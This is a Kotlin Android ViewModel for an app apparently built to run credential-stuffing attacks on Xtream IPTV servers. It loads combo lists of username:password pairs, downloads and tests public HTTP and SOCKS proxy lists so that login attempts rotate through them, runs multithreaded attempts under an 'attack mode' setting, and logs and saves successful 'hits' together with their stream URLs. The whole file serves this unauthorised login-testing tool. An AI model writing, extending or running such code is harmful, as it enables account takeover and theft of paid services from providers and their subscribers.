package com.ascan.ascanagent.ui

import android.app.Application
import android.content.Context
import android.net.Uri
import android.provider.OpenableColumns
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.runtime.snapshots.SnapshotStateList
import androidx.lifecycle.AndroidViewModel
import androidx.lifecycle.viewModelScope
import com.ascan.ascanagent.ScanService
import com.ascan.ascanagent.data.AppConfig
import com.ascan.ascanagent.data.AtkMode
import com.ascan.ascanagent.data.ComboMode
import com.ascan.ascanagent.data.ComboSlot
import com.ascan.ascanagent.data.Credential
import com.ascan.ascanagent.data.Hit
import com.ascan.ascanagent.data.HitStorage
import com.ascan.ascanagent.data.ProbeResult
import com.ascan.ascanagent.data.RemoteVersion
import com.ascan.ascanagent.data.ScanOrder
import com.ascan.ascanagent.data.ScanStats
import com.ascan.ascanagent.data.ScannerEngine
import com.ascan.ascanagent.data.ServerStatus
import com.ascan.ascanagent.data.UpdateChecker
import com.ascan.ascanagent.data.XtreamApi
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.io.BufferedReader
import java.io.InputStreamReader
import java.util.concurrent.atomic.AtomicInteger

class ScanViewModel(app: Application) : AndroidViewModel(app) {

    private val engine = ScannerEngine()

    private val prefs = app.getSharedPreferences("ascan_prefs", Context.MODE_PRIVATE)

    /** Lista dinamica de servidores (antes eram 5 campos fixos). */
    val servers: SnapshotStateList<String> = mutableStateListOf()

    var threads by mutableStateOf("20")
    var mode by mutableStateOf(AtkMode.ADAPTATIVO)
    var scanOrder by mutableStateOf(ScanOrder.SEQUENCIAL)
    var comboMode by mutableStateOf(ComboMode.FILA)
    var scannerNick by mutableStateOf("")

    /** Nomes dos combos online que estavam carregados (p/ restaurar). */
    private var savedOnlineCombos: List<String> = emptyList()

    var loadedCombos by mutableStateOf<List<ComboSlot>>(emptyList())
    val comboCount: Int get() = loadedCombos.sumOf { it.items.size }
    val comboName: String
        get() = when {
            loadedCombos.isEmpty() -> ""
            loadedCombos.size == 1 -> loadedCombos[0].name
            else -> "${loadedCombos.size} combos"
        }

    var comboList by mutableStateOf<List<Pair<String, String>>>(emptyList())
    var selectedCombo by mutableStateOf("")
    var comboSource by mutableStateOf("")

    var proxyCount by mutableStateOf(0)
    var proxyLoading by mutableStateOf(false)
    private var proxies: List<String> = emptyList()

    var running by mutableStateOf(false)
    var paused by mutableStateOf(false)
    var probing by mutableStateOf(false)
    var stats by mutableStateOf(ScanStats())
    var ranking by mutableStateOf<List<ServerStatus>>(emptyList())
    var probeResults by mutableStateOf<List<ProbeResult>>(emptyList())
    var hits = mutableStateListOf<Hit>()
    var logs = mutableStateListOf<String>()
    var statusText by mutableStateOf("Pronto")
    var lastM3u by mutableStateOf("")
    var loadingCombo by mutableStateOf(false)
    var updateInfo by mutableStateOf<RemoteVersion?>(null)
    var showUpdate by mutableStateOf(false)
    var downloadProgress by mutableStateOf(-1)
    var downloadError by mutableStateOf("")

    var showProxyPaste by mutableStateOf(false)
    var proxyPasteText by mutableStateOf("")

    init {
        loadPrefs()
        engine.onStats = { s ->
            viewModelScope.launch(Dispatchers.Main.immediate) { stats = s }
        }
        engine.onHit = { h ->
            viewModelScope.launch(Dispatchers.Main.immediate) {
                try {
                    hits.add(0, h)
                    if (hits.size > 200) hits.removeAt(hits.lastIndex)
                    lastM3u = h.m3u
                    log("[HIT] (${h.server}) ${h.user}:${h.pass}")
                } catch (_: Exception) {
                }
            }
            viewModelScope.launch(Dispatchers.IO) {
                try {
                    val path = HitStorage.save(getApplication(), h)
                    viewModelScope.launch(Dispatchers.Main.immediate) {
                        if (path.isNotBlank()) log("Salvo: ${path.substringAfterLast('/')}")
                        else log("Hit OK (pasta app)")
                    }
                } catch (_: Exception) {
                }
            }
        }
        engine.onLog = { msg ->
            viewModelScope.launch(Dispatchers.Main.immediate) { log(msg) }
        }
        engine.onServerStatus = { list ->
            viewModelScope.launch(Dispatchers.Main.immediate) { ranking = list }
        }
        engine.onFinished = {
            viewModelScope.launch(Dispatchers.Main.immediate) {
                running = false
                paused = false
                statusText = "Parado"
                ScanService.stop(getApplication())
            }
        }
        refreshCombos()
        checkUpdate()
    }

    // ------------------------------------------------------------------
    // Persistencia da configuracao (antes tudo se perdia ao fechar o app).
    // Salva servidores, threads, modo, ordem, modo de combo, apelido e os
    // combos ONLINE carregados (que sao baixados de novo na abertura).
    // ------------------------------------------------------------------

    fun loadPrefs() {
        val savedServers = prefs.getStringSet("servers", null)?.toList().orEmpty()
        servers.clear()
        servers.addAll(savedServers.take(10))
        if (servers.isEmpty()) servers.add("")
        threads = prefs.getString("threads", "20") ?: "20"
        mode = runCatching { AtkMode.valueOf(prefs.getString("mode", AtkMode.ADAPTATIVO.name) ?: "") }
            .getOrDefault(AtkMode.ADAPTATIVO)
        scanOrder = runCatching { ScanOrder.valueOf(prefs.getString("order", ScanOrder.SEQUENCIAL.name) ?: "") }
            .getOrDefault(ScanOrder.SEQUENCIAL)
        comboMode = runCatching { ComboMode.valueOf(prefs.getString("combo_mode", ComboMode.FILA.name) ?: "") }
            .getOrDefault(ComboMode.FILA)
        scannerNick = prefs.getString("nick", "") ?: ""
        savedOnlineCombos = prefs.getStringSet("online_combos", null)?.toList().orEmpty()
        // Proxies: restaura a ultima lista boa p/ nao abrir zerado.
        val cachedProxies = loadProxyCache()
        if (cachedProxies.isNotEmpty()) {
            proxies = cachedProxies
            proxyCount = cachedProxies.size
        }
    }

    fun savePrefs() {
        prefs.edit()
            .putStringSet("servers", servers.map { it.trim() }.filter { it.isNotEmpty() }.toSet())
            .putString("threads", threads)
            .putString("mode", mode.name)
            .putString("order", scanOrder.name)
            .putString("combo_mode", comboMode.name)
            .putString("nick", scannerNick)
            .putStringSet(
                "online_combos",
                loadedCombos.filter { it.source == "online" }.map { it.name }.toSet()
            )
            .apply()
    }

    override fun onCleared() {
        savePrefs()
        super.onCleared()
    }

    fun addServer() {
        if (servers.size < 10) {
            servers.add("")
            savePrefs()
        } else log("Máximo 10 servidores")
    }

    fun removeServer(index: Int) {
        if (index !in servers.indices) return
        servers.removeAt(index)
        if (servers.isEmpty()) servers.add("")
        savePrefs()
    }

    fun checkUpdate() {
        viewModelScope.launch {
            val remote = withContext(Dispatchers.IO) { UpdateChecker.fetch() } ?: return@launch
            if (UpdateChecker.isNewer(remote.version)) {
                updateInfo = remote
                showUpdate = true
                log("Update: ${remote.version} \u2014 ${remote.message}")
            }
        }
    }

    fun dismissUpdate() {
        showUpdate = false
        downloadProgress = -1
        downloadError = ""
    }

    fun applyUpdate() {
        val info = updateInfo ?: return
        if (info.apkUrl.isBlank()) {
            downloadError = "URL vazia"
            return
        }
        viewModelScope.launch {
            downloadProgress = 0
            downloadError = ""
            val err = withContext(Dispatchers.IO) {
                UpdateChecker.downloadAndInstall(getApplication(), info.apkUrl, info.sha256) { p ->
                    viewModelScope.launch(Dispatchers.Main.immediate) { downloadProgress = p }
                }
            }
            if (err != null) {
                downloadProgress = -2
                downloadError = err
                log("Update falhou: $err")
            } else {
                downloadProgress = 100
                log("APK baixado \u2014 confirme a instala\u00e7\u00e3o")
                showUpdate = false
            }
        }
    }

    fun log(msg: String) {
        logs.add(0, msg)
        if (logs.size > 80) logs.removeAt(logs.lastIndex)
    }

    fun currentServers(): List<String> =
        servers
            .map { it.trim() }
            .filter { it.isNotEmpty() }
            .map { XtreamApi.normServer(it) }
            .distinct()

    fun testServers() {
        val servers = currentServers()
        if (servers.isEmpty()) {
            log("Informe ao menos 1 servidor")
            return
        }
        if (running || probing) return
        // 1 login real com a 1a credencial do 1o combo, quando houver.
        val testCred = loadedCombos.firstOrNull()?.items?.firstOrNull()
        viewModelScope.launch {
            probing = true
            statusText = "Testando"
            log("Testando ${servers.size} servidor(es)..." + if (testCred != null) " (com login)" else "")
            val results = withContext(Dispatchers.IO) {
                servers.map { host -> async { XtreamApi.probeServer(host, cred = testCred) } }.awaitAll()
            }
            probeResults = results
            ranking = results.map {
                ServerStatus(host = it.host, state = it.state, hits = 0, detail = it.detail)
            }
            results.forEach { r ->
                val icon = when (r.state) {
                    "ONLINE" -> "\ud83d\udfe2"
                    "PROT" -> "\ud83d\udfe0"
                    "TIMEOUT" -> "\ud83d\udfe1"
                    else -> "\ud83d\udd34"
                }
                log("$icon ${r.host} \u2192 ${r.state} (${r.detail})")
            }
            probing = false
            statusText = "Pronto"
        }
    }

    fun refreshCombos() {
        viewModelScope.launch {
            loadingCombo = true
            val list = withContext(Dispatchers.IO) { XtreamApi.listGithubCombos() }
            comboList = list
            if (selectedCombo.isEmpty() && list.isNotEmpty()) selectedCombo = list.first().first
            loadingCombo = false
            restoreOnlineCombos()
        }
    }

    /** Baixa de novo os combos online que estavam carregados antes de fechar. */
    private fun restoreOnlineCombos() {
        val names = savedOnlineCombos
        if (names.isEmpty()) return
        savedOnlineCombos = emptyList()
        viewModelScope.launch {
            loadingCombo = true
            for (name in names) {
                if (loadedCombos.size >= AppConfig.MAX_COMBOS) break
                if (loadedCombos.any { it.name == name }) continue
                val item = comboList.find { it.first == name } ?: continue
                val text = withContext(Dispatchers.IO) { XtreamApi.fetchText(item.second) }
                if (text != null) applyComboParsed(XtreamApi.parseCombo(text), item.first, "online")
            }
            loadingCombo = false
        }
    }

    fun loadSelectedCombo() {
        val item = comboList.find { it.first == selectedCombo } ?: return
        viewModelScope.launch {
            loadingCombo = true
            val text = withContext(Dispatchers.IO) { XtreamApi.fetchText(item.second) }
            if (text != null) applyComboParsed(XtreamApi.parseCombo(text), item.first, "online")
            else log("Falha ao baixar combo")
            loadingCombo = false
        }
    }

    fun loadComboFromUri(uri: Uri) {
        viewModelScope.launch {
            loadingCombo = true
            log("Lendo combo do celular...")
            val result = withContext(Dispatchers.IO) {
                try {
                    val cr = getApplication<Application>().contentResolver
                    var displayName = "combo_local.txt"
                    cr.query(uri, arrayOf(OpenableColumns.DISPLAY_NAME), null, null, null)?.use { c ->
                        if (c.moveToFirst()) {
                            val idx = c.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                            if (idx >= 0) displayName = c.getString(idx) ?: displayName
                        }
                    }
                    val list = ArrayList<Credential>(4096)
                    cr.openInputStream(uri)?.use { input ->
                        BufferedReader(InputStreamReader(input, Charsets.UTF_8)).use { br ->
                            // Mesmo parse do combo online: 1o ':' separa,
                            // senha com ':' nao quebra, linhas deduplicadas.
                            val text = br.readText()
                            list.addAll(XtreamApi.parseCombo(text))
                        }
                    }
                    list to displayName
                } catch (e: Exception) {
                    emptyList<Credential>() to ("erro: ${e.javaClass.simpleName}")
                }
            }
            val (items, name) = result
            if (items.isEmpty()) log("Combo local vazio ou inv\u00e1lido ($name)")
            else applyComboParsed(items, name, "local")
            loadingCombo = false
        }
    }

    private fun applyComboParsed(items: List<Credential>, name: String, source: String) {
        if (items.isEmpty()) return
        if (loadedCombos.size >= AppConfig.MAX_COMBOS) {
            log("M\u00e1ximo ${AppConfig.MAX_COMBOS} combos. Remova um antes.")
            return
        }
        var finalName = name
        if (loadedCombos.any { it.name == finalName }) {
            finalName = "$name ($source)"
            if (loadedCombos.any { it.name == finalName }) {
                log("Combo \"$name\" j\u00e1 est\u00e1 na lista")
                return
            }
        }
        val slot = ComboSlot(name = finalName, items = items, source = source)
        loadedCombos = loadedCombos + slot
        comboSource = source
        selectedCombo = name
        savePrefs()
        val tag = when (source) {
            "local" -> "\ud83d\udcf1 Local"
            else -> "\u2601 Online"
        }
        log("$tag \u00b7 $finalName \u2014 ${items.size}  (${loadedCombos.size}/${AppConfig.MAX_COMBOS})")
    }

    fun removeCombo(index: Int) {
        if (index !in loadedCombos.indices) return
        val removed = loadedCombos[index]
        loadedCombos = loadedCombos.toMutableList().also { it.removeAt(index) }
        savePrefs()
        log("Removido: ${removed.name}")
    }

    fun clearCombo() {
        loadedCombos = emptyList()
        comboSource = ""
        savePrefs()
        log("Combos limpos")
    }

    fun clearHits() {
        hits.clear()
        lastM3u = ""
        log("Hits da tela limpos (arquivos no Download ficam)")
    }

    fun hitsAsText(): String =
        hits.joinToString("\n\n") { it.text.ifBlank { "${it.user}:${it.pass}" } }

    fun hitsUserPass(): String =
        hits.joinToString("\n") { "${it.user}:${it.pass}" }

    private fun parseProxyLine(line: String, defaultScheme: String = "http"): String? {
        val p = line.trim()
        if (p.isEmpty() || p.startsWith("#") || ':' !in p || ' ' in p || p.length > 90) return null
        return when {
            p.startsWith("socks5://", true) || p.startsWith("socks4://", true) ||
                p.startsWith("socks://", true) || p.startsWith("http://", true) ||
                p.startsWith("https://", true) -> p
            defaultScheme == "socks5" -> "socks5://$p"
            else -> "http://$p"
        }
    }

    /**
     * Testa uma amostra dos candidatos e devolve SO os que responderam.
     * Listas publicas de proxy vem com a maioria morta; completar a lista
     * com nao-testados (como era antes) so faz o scan perder tempo.
     * Lotes em paralelo (antes: 6 lotes sequenciais de 100) e timeout de
     * 1,5s — proxy bom responde rapido; o resto so trava a fila.
     * @return (bons, testados)
     */
    private suspend fun testProxyBatch(candidates: List<String>, maxTest: Int = 600): Pair<List<String>, Int> {
        val sample = candidates.distinct().shuffled().take(maxTest)
        if (sample.isEmpty()) return emptyList<String>() to 0
        val done = AtomicInteger(0)
        val good = withContext(Dispatchers.IO) {
            sample.chunked(150).map { chunk ->
                async {
                    val res = chunk.map { px ->
                        async { if (XtreamApi.testProxy(px, 1500)) px else null }
                    }.awaitAll().filterNotNull()
                    val n = done.addAndGet(chunk.size)
                    withContext(Dispatchers.Main) { log("Testando proxies $n/${sample.size}…") }
                    res
                }
            }.awaitAll().flatten()
        }
        return good to sample.size
    }

    /** Ultima lista boa de proxies, p/ mostrar na hora enquanto atualiza. */
    private fun loadProxyCache(): List<String> =
        prefs.getString("proxies_cache", null)
            ?.lineSequence()?.map { it.trim() }?.filter { it.isNotEmpty() }
            ?.distinct()?.take(2000)?.toList().orEmpty()

    private fun saveProxyCache(list: List<String>) {
        prefs.edit().putString("proxies_cache", list.joinToString("\n")).apply()
    }

    private fun clearProxyCache() {
        prefs.edit().remove("proxies_cache").apply()
    }

    fun loadProxiesOnline() {
        if (proxyLoading) return
        viewModelScope.launch {
            proxyLoading = true
            // Cache: mostra a ultima lista boa na hora e atualiza em 2o plano.
            val cached = loadProxyCache()
            if (cached.isNotEmpty() && proxies.isEmpty()) {
                proxies = cached
                proxyCount = cached.size
                log("Proxies em cache: $proxyCount (atualizando…)")
            } else {
                log("Baixando e filtrando proxies...")
            }
            val sources = listOf(
                "http" to "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=3000&country=all&ssl=all&anonymity=all",
                "http" to "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=BR,US,DE,NL,FR",
                "http" to "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
                "http" to "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
                "http" to "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
                "http" to "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
                "http" to "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
                "http" to "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
                "http" to "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
                "http" to "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
                "socks5" to "https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5",
                "socks5" to "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=5000",
                "socks5" to "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
                "socks5" to "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
                "socks5" to "https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/socks5.txt",
                "socks5" to "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
                "socks5" to "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
                "socks5" to "https://cdn.jsdelivr.net/gh/proxifly/free-proxy-list@main/proxies/protocols/socks5/data.txt",
                "socks5" to "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
                "socks5" to "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt"
            )
            // Download EM PARALELO: antes eram 20 fontes SEQUENCIAIS com
            // ate 10s cada — isso sozinho passava de 1 min. Agora o tempo
            // total e o da fonte mais lenta (~2-5s).
            val done = AtomicInteger(0)
            val lists = withContext(Dispatchers.IO) {
                sources.map { (scheme, u) ->
                    async {
                        val t = XtreamApi.fetchText(u, 8)
                        val n = done.incrementAndGet()
                        val list = mutableListOf<String>()
                        if (t != null) {
                            t.lineSequence().forEach { line ->
                                parseProxyLine(line, scheme)?.let { list += it }
                            }
                        }
                        withContext(Dispatchers.Main) {
                            log(
                                if (t != null) "Baixando fontes $n/${sources.size}… (+${list.size})"
                                else "Baixando fontes $n/${sources.size}… (sem resposta)"
                            )
                        }
                        list
                    }
                }.awaitAll()
            }
            val raw = lists.flatten().distinct().take(8000)
            // So-online: testa uma amostra bem maior e mantem SO quem
            // passou — sem completar a lista com nao-testados.
            val (good, tested) = testProxyBatch(raw, 600)
            if (good.isNotEmpty()) {
                proxies = good.distinct().take(2000)
                proxyCount = proxies.size
                saveProxyCache(proxies)
            } else if (proxies.isEmpty()) {
                // Refresh nao achou nada e nao havia cache: fica zerado.
                proxies = emptyList()
                proxyCount = 0
            }
            // Se o refresh falhou mas havia cache, o cache continua valendo.
            proxyLoading = false
            val httpN = proxies.count { it.startsWith("http", true) }
            val socksN = proxies.count { it.startsWith("socks", true) }
            log(if (proxyCount > 0) "Proxies OK: $proxyCount bons de $tested testados · HTTP $httpN · SOCKS $socksN" else "Nenhum proxy passou no teste ($tested testados)")
        }
    }

    fun clearProxies() {
        proxies = emptyList()
        proxyCount = 0
        proxyLoading = false
        clearProxyCache()
        log("Proxies limpos (direto)")
    }

    fun applyProxyPaste(text: String) {
        val found = mutableListOf<String>()
        text.lineSequence().forEach { line ->
            parseProxyLine(line, "http")?.let { found += it }
        }
        showProxyPaste = false
        proxyPasteText = ""
        if (found.isEmpty()) {
            proxies = emptyList()
            proxyCount = 0
            log("Nenhum proxy v\u00e1lido no texto")
            return
        }
        if (proxyLoading) return
        viewModelScope.launch {
            proxyLoading = true
            log("Testando proxies colados (so-online)...")
            val (good, tested) = testProxyBatch(found, 600)
            proxies = good.distinct().take(5000)
            proxyCount = proxies.size
            proxyLoading = false
            log(if (proxyCount > 0) "Offline \u00b7 $proxyCount bons de $tested testados" else "Nenhum proxy colado passou no teste ($tested testados)")
        }
    }

    fun loadProxiesFromRepo() {
        if (proxyLoading) return
        viewModelScope.launch {
            proxyLoading = true
            log("Carregando proxies do reposit\u00f3rio...")
            val found = mutableListOf<String>()
            withContext(Dispatchers.IO) {
                val body = XtreamApi.fetchText(AppConfig.PROXIES_API, 20) ?: return@withContext
                try {
                    val arr = org.json.JSONArray(body)
                    for (i in 0 until arr.length()) {
                        val o = arr.getJSONObject(i)
                        val name = o.optString("name")
                        val dl = o.optString("download_url")
                        if (!name.endsWith(".txt", true)) continue
                        val t = XtreamApi.fetchText(dl, 20) ?: continue
                        t.lineSequence().forEach { line ->
                            parseProxyLine(line, "http")?.let { found += it }
                        }
                    }
                } catch (_: Exception) {}
            }
            // So-online tambem aqui: o repo entrava sem testar nada.
            val (good, tested) = testProxyBatch(found, 600)
            proxies = good.distinct().take(2000)
            proxyCount = proxies.size
            proxyLoading = false
            log(if (proxyCount > 0) "Repo \u00b7 $proxyCount bons de $tested testados" else "Nenhum proxy do repo passou no teste ($tested testados)")
        }
    }

    fun start() {
        val servers = currentServers()
        if (servers.isEmpty()) {
            log("Informe ao menos 1 servidor")
            return
        }
        if (loadedCombos.isEmpty()) {
            log("Carregue ao menos 1 combo (Online ou Celular)")
            return
        }
        val thr = threads.toIntOrNull()?.coerceIn(1, 64) ?: 20
        savePrefs()
        running = true
        paused = false
        statusText = "Rodando"
        hits.clear()
        stats = ScanStats(totalCombo = comboCount, proxies = proxyCount)
        try { ScanService.start(getApplication()) } catch (_: Exception) {}
        engine.start(servers, loadedCombos, thr, mode, proxies, scanOrder, comboMode, scannerNick.trim())
    }

    fun togglePause() {
        if (!running) return
        if (paused) {
            engine.resume()
            paused = false
            statusText = "Rodando"
        } else {
            engine.pause()
            paused = true
            statusText = "Pausado"
        }
    }

    fun stop() {
        engine.stop()
        running = false
        paused = false
        statusText = "Parado"
        savePrefs()
        try { ScanService.stop(getApplication()) } catch (_: Exception) {}
    }
}
